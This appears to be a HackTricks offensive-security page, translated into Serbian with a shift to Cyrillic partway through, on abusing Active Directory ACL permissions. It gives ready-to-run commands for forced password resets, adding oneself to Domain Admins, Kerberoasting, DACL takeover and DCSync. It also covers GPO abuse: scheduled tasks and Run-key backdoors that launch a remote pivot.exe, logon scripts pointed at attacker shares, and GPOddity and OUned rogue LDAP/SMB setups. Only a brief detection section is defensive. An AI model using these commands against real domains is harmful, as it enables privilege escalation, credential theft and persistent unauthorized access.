# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Zloupotreba ACL-ova/ACE-ova u Active Directory-ju

{{#include ../../../banners/hacktricks-training.md}}

**Ova stranica je uglavnom sažetak tehnika iz** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **i** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Za više detalja pogledajte originalne članke.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Za zloupotrebu ACL-ova objekata koji su obrisani i ponovno aktiviranje naloga pogledajte [ponovno aktiviranje iz korpe za otpatke AD-a](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Prava GenericAll nad korisnikom**

Ova privilegija napadaču daje potpunu kontrolu nad ciljanim korisničkim nalogom. Kada se potvrde prava `GenericAll` pomoću komande `Get-ObjectAcl`, napadač može da:

- **Promeni lozinku ciljnog naloga**: pomoću `net user <username> <password> /domain` napadač može da resetuje lozinku korisnika.
- U Linuxu isto možete da uradite preko SAMR-a pomoću Samba komande `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Ako je nalog onemogućen, uklonite UAC zastavicu**: `GenericAll` omogućava uređivanje atributa `userAccountControl`. U Linuxu, BloodyAD može da ukloni zastavicu `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Ciljano Kerberoasting napadanje**: Dodelite SPN korisničkom nalogu da biste ga učinili podložnim Kerberoasting napadu, a zatim upotrebite Rubeus i targetedKerberoast.py da biste izdvojili hash vrednosti ulaznica za dodelu ulaznica (TGT) i pokušali da ih razbijete.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Ciljano ASREPRoasting napadanje**: Isključite prethodnu autentifikaciju za korisnika i tako njegov nalog učinite ranjivim na ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Shadow Credentials / Key Credential Link**: Sa pravom `GenericAll` nad korisnikom možete da dodate akreditive zasnovane na sertifikatu i da se autentifikujete kao taj korisnik bez promene lozinke. Pogledajte:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Prava GenericAll nad grupom**

Ova privilegija omogućava napadaču da menja članstvo u grupi ako ima prava `GenericAll` nad grupom kao što je `Domain Admins`. Nakon što identifikuje razlikovno ime grupe pomoću komande `Get-NetGroup`, napadač može da:

- **Dodavanje sebe u grupu Domain Admins**: To se može uraditi direktnim komandama ili pomoću modula kao što su Active Directory ili PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- U Linuxu možete da iskoristite i BloodyAD da biste se dodali u proizvoljne grupe ako imate prava GenericAll/Write za menjanje članstva u njima. Ako je ciljna grupa ugnježdena u grupu „Remote Management Users“, odmah ćete dobiti WinRM pristup hostovima koji poštuju tu grupu:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write nad računarom/korisnikom**

Ove privilegije nad objektom računara ili korisničkim nalogom omogućavaju:

- **Kerberos delegiranje sa ograničenjima zasnovano na resursima**: Omogućava preuzimanje kontrole nad objektom računara.
- **Shadow Credentials**: Ovom tehnikom možete da se predstavljate kao računar ili korisnički nalog tako što ćete iskoristiti privilegije za kreiranje shadow credentials.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Premeštanje objekta u OU sa nasleđenim dozvolama

Putanja može da kombinuje **prava za premeštanje naloga** sa **pravima upisa nasleđenim iz odredišne OU**, čak i kada nijedan od principal-a u početku ne može da menja osetljive atribute naloga. Proverite dozvole za premeštanje izvornog objekta i `CreateChild` na odredištu, premestite objekat, a zatim ponovo proverite njegov efektivni DACL. Na primer, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` u powerview.py premešta korisnika; kontrolisana grupa sa nasleđenim pravom `GenericWrite` na toj OU jedinici zatim može da doda [shadow credential](shadow-credentials.md). Samo premeštanje ne stvara nasleđeno pravo.<sup>[[18]](#references)</sup>

Ako imate `GenericAll` nad OU jedinicom, ali ne i odgovarajući nasleđeni ACE, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` može da doda jedan za njene potomke. Posebno testirajte ciljni nalog: **na nalozima zaštićenim pomoću AdminSDHolder nasleđivanje je onemogućeno**, pa ACE na OU jedinici može da utiče na obične korisnike, ali ne i na zaštićenog korisnika. Pogledajte [AdminSDHolder i SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Postoji i zaseban put zloupotrebe kada privilegovana skripta za zakazano čišćenje bira OU jedinice na osnovu ACE-ova na koje napadač može da utiče, a zatim pokreće `Set-ADObject -Clear adminCount` **i** `$acl.SetAccessRuleProtection($False, $False)` nad njihovim potomcima. Ako možete da menjate DACL OU jedinice, dodelite grupi koju skripta proverava potreban ACE sa pravom `ExtendedRight` ili `GenericAll`; posebno proverite da li možete da pokrenete zadatak. Privilegovani zadatak tada može ponovo da omogući nasleđivanje na prethodno zaštićenom nalogu, čime se omogućava primena ACE-a OU jedinice. Potvrdite tačnu skriptu, dozvolu za pokretanje i rezultujući DACL; samo uklanjanje vrednosti `adminCount` ne omogućava ponovo nasleđivanje, a SDProp može ponovo da zaštiti naloge koji ostaju u zaštićenim grupama.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty nad grupom**

Ako korisnik ima prava `WriteProperty` nad svim objektima za određenu grupu (npr. `Domain Admins`), može da:

- **Dodaju sebe u grupu Domain Admins**: To se može postići kombinovanjem komandi `net user` i `Add-NetGroupUser`; ovaj metod omogućava eskalaciju privilegija unutar domena.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (članstvo u grupi)**

Ova privilegija omogućava napadačima da dodaju sebe u određene grupe, kao što je `Domain Admins`, pomoću komandi koje direktno menjaju članstvo u grupi. Sledeći niz komandi omogućava samostalno dodavanje:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (sopstveno članstvo)**

Slična privilegija omogućava napadačima da direktno dodaju sebe u grupe menjanjem svojstava grupe, ako imaju pravo `WriteProperty` nad tim grupama. Provera i korišćenje ove privilegije obavljaju se pomoću:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Pravo `ExtendedRight` nad korisnikom za `User-Force-Change-Password` omogućava promenu lozinke bez poznavanja trenutne lozinke. Provera ovog prava i njegovo iskorišćavanje mogu se obaviti putem PowerShell-a ili drugih alata komandne linije; na raspolaganju je više načina za promenu korisničke lozinke, uključujući interaktivne sesije i jednolinijske komande za neinteraktivna okruženja. Komande obuhvataju sve, od jednostavnih PowerShell poziva do upotrebe alata `rpcclient` u Linux-u, što pokazuje raznovrsnost načina napada.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner nad grupom**

Ako napadač utvrdi da ima pravo `WriteOwner` nad grupom, može da promeni vlasnika grupe i postavi sebe za vlasnika. To je naročito značajno kada je grupa o kojoj je reč `Domain Admins`, jer promena vlasništva omogućava širu kontrolu nad atributima i članstvom grupe. Proces podrazumeva pronalaženje odgovarajućeg objekta pomoću komande `Get-ObjectAcl`, a zatim korišćenje komande `Set-DomainObjectOwner` za izmenu vlasnika, bilo pomoću SID-a ili imena.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite nad korisnikom**

Ova dozvola napadaču omogućava izmenu korisničkih svojstava. Konkretno, uz pristup `GenericWrite`, napadač može da promeni putanju do korisničke skripte za prijavljivanje kako bi se pri prijavljivanju korisnika izvršila zlonamerna skripta. To se postiže komandom `Set-ADObject`, kojom se svojstvo `scriptpath` ciljnog korisnika ažurira tako da pokazuje na napadačevu skriptu.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Uži ACE `WriteProperty`, ograničen na korisnikov atribut [`scriptPath`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e), može biti dovoljan; `GenericWrite` nije neophodan. Uparite tu dozvolu nad atributom sa skriptom koja se može menjati u stablu domena `SYSVOL\<domain>\scripts` ili `NETLOGON`, a zatim procenite da li će se ciljni korisnik verovatno prijaviti i doći do skripte. Skripta se pri prijavljivanju izvršava u kontekstu tog korisnika. Zasebno proverite efektivne ACL-ove za AD i fajlove/deljenja; podudarajući ACE „Allow“ ili direktorijum u koji se može upisivati sami po sebi ne potvrđuju ceo put.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite nad grupom**

Ova privilegija napadačima omogućava da manipulišu članstvom u grupi, na primer, da sebe ili druge korisnike dodaju u određene grupe. Postupak obuhvata kreiranje objekta sa akreditivima, njegovo korišćenje za dodavanje ili uklanjanje korisnika iz grupe i proveru promena članstva pomoću PowerShell komandi.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- U Linuxu, Samba komanda `net` može da dodaje/uklanja članove ako imate dozvolu `GenericWrite` nad grupom (korisno kada PowerShell/RSAT nisu dostupni):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Vlasništvo nad AD objektom i privilegije `WriteDACL` nad njim omogućavaju napadaču da sebi dodeli privilegije `GenericAll` nad tim objektom. To se postiže manipulacijom ADSI-jem, čime se omogućava potpuna kontrola nad objektom i mogućnost izmene članstva u njegovim grupama. Uprkos tome, postoje ograničenja pri pokušaju iskorišćavanja ovih privilegija pomoću cmdleta `Set-Acl` / `Get-Acl` iz modula Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Brzo preuzimanje kontrole pomoću WriteDACL/WriteOwner (PowerView)

Ako imate `WriteOwner` i `WriteDacl` nad korisničkim ili servisnim nalogom, možete preuzeti potpunu kontrolu i resetovati njegovu lozinku pomoću PowerView-a, bez poznavanja stare lozinke:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Ako imate samo `WriteOwner`, možda ćete prvo morati da promenite vlasnika tako da to budete vi:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Nakon resetovanja lozinke proverite pristup pomoću bilo kog protokola (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replikacija domena (DCSync)**

Napad DCSync koristi određene dozvole za replikaciju na domenu da bi se predstavio kao kontroler domena i sinhronizovao podatke, uključujući korisničke akreditive. Za ovu moćnu tehniku potrebne su dozvole kao što je `DS-Replication-Get-Changes`, što napadačima omogućava da izvuku osetljive informacije iz AD okruženja bez direktnog pristupa kontroleru domena.<sup>[[5]](#references)</sup> [**Saznajte više o napadu DCSync ovde.**](../dcsync.md)

## Delegiranje GPO-a <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delegiranje GPO-ova

Delegirani pristup za upravljanje objektima smernica grupe (GPO-ovima) može predstavljati značajan bezbednosni rizik. Na primer, ako se korisniku kao što je `offense\spotless` dodele prava za upravljanje GPO-ovima, on može imati privilegije kao što su **WriteProperty**, **WriteDacl** i **WriteOwner**. Ove dozvole mogu biti zloupotrebljene u zlonamerne svrhe, što se može utvrditi pomoću PowerView-a: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Nabrajanje dozvola za GPO-ove

Da bi se otkrili pogrešno konfigurisani GPO-ovi, mogu se povezati cmdlet-i iz paketa PowerSploit. Tako se mogu otkriti GPO-ovi kojima određeni korisnik ima dozvolu da upravlja: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Računari na koje se primenjuje određena smernica**: Moguće je utvrditi na koje se računare primenjuje određeni GPO, što pomaže u razumevanju obima potencijalnog uticaja. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Smernice primenjene na određeni računar**: Da biste videli koje se smernice primenjuju na određenom računaru, mogu se koristiti komande kao što je `Get-DomainGPO`.

**Organizacione jedinice na koje se primenjuje određena smernica**: Organizacionе jedinice (OU) na koje utiče određena smernica mogu se identifikovati pomoću `Get-DomainOU`.

Možete koristiti i alat [**GPOHound**](https://github.com/cogiceo/GPOHound) za nabrajanje GPO-ova i pronalaženje problema u njima.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Zloupotreba GPO-a – New-GPOImmediateTask

Pogrešno konfigurisani GPO-ovi mogu se iskoristiti za izvršavanje koda, na primer, kreiranjem neposrednog zakazanog zadatka. To se može iskoristiti za dodavanje korisnika u grupu lokalnih administratora na pogođenim računarima i značajno povećanje privilegija:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Modul GroupPolicy – zloupotreba GPO-a

Modul GroupPolicy, ako je instaliran, omogućava kreiranje i povezivanje novih GPO-ova, kao i podešavanje preferenci, poput vrednosti registratora za pokretanje zadnjih vrata na pogođenim računarima. Ovaj metod zahteva da se GPO ažurira i da se korisnik prijavi na računar kako bi se promene izvršile:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse – zloupotreba GPO-a

SharpGPOAbuse omogućava zloupotrebu postojećih GPO-ova dodavanjem zadataka ili izmenom postavki, bez potrebe za kreiranjem novih GPO-ova. Ovaj alat zahteva izmenu postojećih GPO-ova ili upotrebu alata RSAT za kreiranje novih pre primene izmena:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Prisilno ažuriranje smernica

GPO-ovi se obično ažuriraju otprilike svakih 90 minuta. Da bi se ubrzao ovaj proces, naročito nakon uvođenja promene, na ciljnom računaru može se pokrenuti komanda `gpupdate /force` radi neposrednog ažuriranja smernica. Ova komanda obezbeđuje da se sve izmene GPO-ova primene bez čekanja na sledeći ciklus automatskog ažuriranja.

### <span class="translation-source-anchor" id="under-the-hood"></span>Ispod haube

Pregledom zakazanih zadataka za određeni GPO, poput `Misconfigured Policy`, može se potvrditi dodavanje zadataka kao što je `evilTask`. Ovi zadaci se kreiraju pomoću skripti ili alata komandne linije radi izmene ponašanja sistema ili eskalacije privilegija.

Struktura zadatka, prikazana u XML konfiguracionoj datoteci koju generiše `New-GPOImmediateTask`, opisuje pojedinosti zakazanog zadatka — uključujući komandu koja će se izvršiti i njene okidače. Ova datoteka prikazuje kako se zakazani zadaci definišu i njima upravlja u okviru GPO-ova i omogućava izvršavanje proizvoljnih komandi ili skripti kao deo primene smernica.

### <span class="translation-source-anchor" id="users-and-groups"></span>Korisnici i grupe

GPO-ovi takođe omogućavaju menjanje članstva korisnika i grupa na ciljanim sistemima. Direktnim uređivanjem datoteka smernica za korisnike i grupe, napadači mogu da dodaju korisnike u privilegovane grupe, kao što je lokalna grupa `administrators`. To je moguće delegiranjem dozvola za upravljanje GPO-ovima, čime se omogućava izmena datoteka smernica radi dodavanja novih korisnika ili promene članstva u grupama.

XML konfiguraciona datoteka za korisnike i grupe opisuje kako se ove promene sprovode. Dodavanjem unosa u ovu datoteku, određenim korisnicima mogu se dodeliti povišene privilegije na svim pogođenim sistemima. Ovaj metod omogućava direktno podizanje privilegija manipulacijom GPO-ovima.

Za bezbednosne postavke kao što su članstvo u lokalnim grupama i korisnička prava, pregledajte i primenjeni GPO predložak na putanji `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` i ACL direktorijuma `SecEdit`. Direktorijum ili datoteka u koju je moguće upisivati predstavlja trag za dalju proveru: efektivni pristup SYSVOL deljenom resursu, ACL-ovi za uskraćivanje pristupa i nasleđeni ACL-ovi, dozvole kontejnera Group Policy, opseg smernice i osvežavanje klijenta i dalje određuju da li promena može da stupi na snagu. Samo članstvo u grupi pod nazivom „GPO Managers” ne daje pravo na uređivanje. [Microsoft dokumentuje ovu putanju predloška i razdvajanje kontejnera Group Policy od predloška.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Pored toga, mogu se razmotriti i dodatni načini za izvršavanje koda ili održavanje trajnog pristupa, kao što su korišćenje skripti za prijavljivanje/odjavljivanje, menjanje ključeva registratora za automatsko pokretanje, instaliranje softvera putem .msi datoteka ili uređivanje konfiguracija usluga. Ove tehnike pružaju različite načine za održavanje pristupa i kontrolu ciljnih sistema zloupotrebom GPO-ova.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Preusmeravanje preuzimanja GPC/GPT-a na lažne, autentifikovane servise

GPO se sastoji od LDAP **kontejnera Group Policy (GPC)** sa metapodacima i **predloška Group Policy (GPT)** koji sadrži datoteke smernica i hostuje se putem SMB-a. Tokom osvežavanja, klijent prati `gPLink` kontejnera, čita navedeni GPC i njegov `gPCFileSysPath`, a zatim preuzima GPT sa te UNC putanje. Prema tome, dozvola za upisivanje u sam GPC ili u `gPLink` organizacione jedinice, lokacije ili domena može se iskoristiti za obradu smernica sa privilegovanim pravima.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Trovanje `gPCFileSysPath` pomoću GPOddity

Ako kontrolisani principal može da upisuje u ciljni GPC (direktno ili putem **NTLM prosleđivanja ka LDAP-u**), zamenite `gPCFileSysPath` UNC putanjom koju hostuje napadač. [GPOddity](https://github.com/synacktiv/GPOddity) automatizuje LDAP izmenu i pruža zlonamerni GPT koji sadrži datoteke smernica zasnovane na modulima ili neposredni zadatak koji klijent Group Policy izvršava kao `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Anonimni SMB deljeni resurs ili onaj koji ne zahteva određene akreditive nije dovoljan na aktuelnim Windows klijentima: SMB Secure Negotiate zahteva dokaz da je autentifikacija uspela, pa lažni servis mora da proveri identitet domena, izvede SMB ključ sesije i ispravno potpisuje svoje odgovore. U ugrađenom režimu konfigurišite GPOddity pomoću kontrolisanog mašinskog naloga i njegovog servisnog ključa, a zatim izaberite teret za računar ili korisnika u odeljku `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Poseban slučaj korisničkog GPO-a:** nakon MS16-072, Windows i dalje uspostavlja dve SMB2 sesije u okviru **iste TCP veze**: korisnička sesija čita `GPT.INI`, a zatim sesija računarskog naloga čita efektivnu konfiguraciju kao što je `ScheduledTasks.xml`. Zato lažni server mora da indeksira stanje autentifikacije, ključeve sesije i ključeve za potpisivanje prema SMB2 `SessionId`, a ne samo prema soketu. Fork Scapy ugrađen u GPOddity/OUned omogućava to putem `SMBStreamSocketMultiplexing` i `SMBServer` koji podržava multipleksiranje; Impacket/Scapy serveri koji podržavaju samo jednu sesiju inače ponovo koriste pogrešno stanje za potpisivanje i ne rade sa korisničkim smernicama.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Trovanje `gPLink` pomoću OUned

Uz `WriteGPLink`, `GenericWrite` ili ekvivalentnu kontrolu nad organizacionom jedinicom, lokacijom ili domenom, napadač može da doda vezu čiji GPC DN pruža LDAP host pod kontrolom napadača. Ovaj način napada prvobitno je predstavio Petros Koutroumpis; [OUned](https://github.com/synacktiv/OUned) automatizuje LDAP upisivanje i lanac zlonamernih GPC/GPT objekata.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Жртва се најпре аутентификује на злонамерни LDAP сервис и добија GPC чији `gPCFileSysPath` показује на злонамерни SMB сервис; затим се аутентификује на SMB и примењује достављени GPT. Зато је OUned-у потребан налог са LDAP SPN-ом, машински налог са HOST SPN-ом за SMB (исти машински налог може да испуни оба услова) и DNS разрешавање или обрнуто прослеђивање које преусмерава портове 389 и 445 на рачунар оператера.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUned-ов уграђени LDAP сервер заснован на Scapy-ју проверава Kerberos/SPNEGO помоћу стварног кључа контролисаног сервиса и из JSON-а испоручује произвољне GPC податке. Празан JSON кључ представља rootDSE, префикси `base64:` означавају бинарне вредности, а сервер подржава додавање/брисање/измену/претраживање и претраге `BASE`, `LEVEL` и `SUBTREE`; може да преговара о заштити без заштите, са интегритетом или поверљивошћу. Тако овај сервис може поново да се користи када друга Windows компонента прати LDAP референцу под контролом нападача, али захтева аутентификовани LDAP.<sup>[[15]](#references)</sup>

Немојте претпоставити да синхронизација лозинке налога у лажни домен репродукује сваки Kerberos кључ: RC4 се изводи из лозинке, док AES string-to-key користи и сол изведену из имена хоста/домена главног налога. Прослеђивањем стварног AES кључа налога у `KerberosSSP` избегава се примена RC4 тако што би се извршила уочљива промена атрибута `msDS-SupportedEncryptionTypes` машинског налога, који може сам да га уписује.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Показатељи за детекцију

Повежите промене атрибута `gPCFileSysPath` или `gPLink` са променама верзије GPO-а и новим XML датотекама за непосредне/планиране задатке. Истражите везе ка неочекиваним контекстима именовања, UNC хостове ван одобреног скупа DC/SYSVOL, DNS записе који преусмеравају имена машинских налога, LDAP/CIFS карте услуга за необичне машинске налоге, и промене атрибута `msDS-SupportedEncryptionTypes` којима се омогућава RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Повезивање GPO-а сајта између домена са подређеног DC-а

Објекти AD сајтова налазе се у шумском контексту именовања Configuration, а не у OU домена. Ако имате контролу над **SYSTEM-ом на уписивом DC-у подређеног домена**, можете да упишете атрибут `gPLink` сајта преко локалне реплике Configuration на том DC-у. GPO хостован у подређеном домену тада може да досегне рачунаре у другим доменима који припадају том сајту, укључујући DC коренског домена. Ово не зависи од убацивања SID-ова преко поверења. Разликује се од поседовања делегиране ACE дозволе `WriteGPLink` на сајту: сам токен администратора подређеног домена није одговарајући безбедносни контекст.<sup>[[19]](#references)[[20]](#references)</sup>

Утврдите сајт циљног DC-а помоћу `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Припремите GPO подређеног домена са радњом на **страни рачунара** , као што је непосредни задатак описан [изнад](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor може да убаци задатак са филтером по имену рачунара, чиме се ограничава који ће хостови на сајту покренути тај задатак.<sup>[[20]](#references)[[22]](#references)</sup> Потврдите да циљни рачунар има дозволе **Читање** и **Примена смерница групе** за GPO подређеног домена и да може да приступи његовом GPC/GPT преко LDAP-а и SMB-а.<sup>[[20]](#references)[[24]](#references)</sup>

Из љуске која ради као SYSTEM **на подређеном DC-у**, усмерите `New-GPLink` на исти тај DC помоћу параметра `-Server`. Без овог преусмеравања, команда cmdlet може да контактира други DC, где локални SYSTEM SID подређеног DC-а не даје овлашћење за писање у сајт. Наведите `-Domain` да би команда cmdlet пронашла GPO у подређеном домену.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Сачекајте репликацију партиције Configuration и освежавање смерница, а затим проверите **примењене смернице на циљном DC-у**, а не само вредност `gPLink`. Пут не успева ако циљ не може да приступи GPO-у подређеног домена или је изузет из примене. За контекст граница поверења погледајте [ескалацију привилегија у шуми](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + отмица UNC путање (ARP лажирање)

`WriteGPLink` над OU-ом/доменом омогућава вам да измените атрибут `gPLink` циљног контејнера и **присилите примену постојећег GPO-а** без измене самог GPO-а. Ово постаје занимљиво када повезани GPO већ упућује на удаљени садржај преко **UNC путања** (`\\HOST\share\...`), јер аутентификовани корисници могу да читају **SYSVOL** и ван мреже траже смернице које се могу поново искористити.<sup>[[11]](#references)</sup>

Радни ток на високом нивоу:

1. Користите BloodHound да пронађете принципал са дозволом `WriteGPLink` над OU-ом и попишете рачунаре/кориснике унутар тог OU-а.
